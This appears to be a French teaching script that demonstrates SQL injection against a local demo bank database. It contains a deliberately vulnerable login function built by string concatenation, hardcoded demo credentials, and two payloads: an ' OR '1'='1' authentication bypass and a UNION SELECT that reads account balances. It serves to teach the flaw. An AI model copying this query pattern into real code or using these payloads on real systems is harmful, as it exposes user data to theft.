"""
injectionsql.py
───────────────────────────────────────────────────────────────
DÉMONSTRATION DE VULNÉRABILITÉ - Injection SQL

⚠️  CE CODE EST VOLONTAIREMENT VULNÉRABLE ⚠️
    Il illustre pourquoi la concaténation de chaînes est dangereuse.
    NE JAMAIS utiliser ce pattern en production.

Pré-requis :
    pip install psycopg2-binary
"""

import psycopg2
import os

# ── Connexion (on utilise bob qui a tous les droits pour la démo) ──────────
DB_CONFIG = {
    "host":     "localhost",
    "port":     5439,
    "dbname":   os.getenv("POSTGRES_DB",       "banque_db"),
    "user":     "bob_the_boss",
    "password": "Bob123!",
}

SEPARATOR = "=" * 60


def get_connection():
    return psycopg2.connect(**DB_CONFIG)


# ─────────────────────────────────────────────────────────────────────────────
# FONCTION VULNÉRABLE : concaténation directe de l'entrée utilisateur
# ─────────────────────────────────────────────────────────────────────────────
def login_vulnerable(username: str, password: str) -> list:
    """
    ❌ MAUVAISE PRATIQUE : la variable `username` est injectée
       directement dans la requête SQL sans aucun filtre.
    """
    query = (
        f"SELECT id_client, nom, email FROM clients "
        f"WHERE nom = '{username}' AND email = '{password}'"
    )
    print(f"\n[REQUÊTE GÉNÉRÉE]\n  {query}\n")

    with get_connection() as conn:
        with conn.cursor() as cur:
            cur.execute(query)          # ← point d'injection
            return cur.fetchall()


# ─────────────────────────────────────────────────────────────────────────────
# SCÉNARIOS D'ATTAQUE
# ─────────────────────────────────────────────────────────────────────────────
def demo_injection():
    print(SEPARATOR)
    print("  DÉMONSTRATION - INJECTION SQL")
    print(SEPARATOR)

    # ── Cas 1 : entrée normale ────────────────────────────────────────────────
    print("\n[CAS 1] Entrée utilisateur légitime")
    print("  username = 'Alice'  |  password = 'alice@bank.fr'")
    try:
        rows = login_vulnerable("Alice", "alice@bank.fr")
        print(f"  Résultat : {rows if rows else 'Aucun résultat (normal si la table est vide)'}")
    except Exception as e:
        print(f"  Erreur : {e}")

    # ── Cas 2 : bypass d'authentification ────────────────────────────────────
    print(f"\n{SEPARATOR}")
    print("\n[CAS 2] ⚠️  INJECTION - Bypass d'authentification classique")
    print("  username = \"' OR '1'='1\" --\"")
    malicious_username = "' OR '1'='1' --"
    try:
        rows = login_vulnerable(malicious_username, "n'importe_quoi")
        print(f"  ⚠️  Résultat : {len(rows)} ligne(s) renvoyée(s) — TOUS les clients exposés !")
        for row in rows:
            print(f"       → {row}")
    except Exception as e:
        print(f"  Erreur DB : {e}")

    # ── Cas 3 : exfiltration via UNION ────────────────────────────────────────
    print(f"\n{SEPARATOR}")
    print("\n[CAS 3] ⚠️  INJECTION - UNION pour lire une autre table")
    print("  Tentative de lire la table `comptes` via UNION SELECT")
    union_payload = (
        "' UNION SELECT id_compte, type_compte, CAST(solde AS VARCHAR) "
        "FROM comptes --"
    )
    try:
        rows = login_vulnerable(union_payload, "x")
        print(f"  ⚠️  Données comptes exfiltrées ({len(rows)} lignes) :")
        for row in rows:
            print(f"       → {row}")
    except Exception as e:
        # Peut échouer selon les données présentes — le vecteur reste réel
        print(f"  Erreur DB (structure/données) : {e}")

    print(f"\n{SEPARATOR}")
    print("  FIN DE LA DÉMO — voir test_securite.py pour la correction")
    print(SEPARATOR)


if __name__ == "__main__":
    demo_injection()
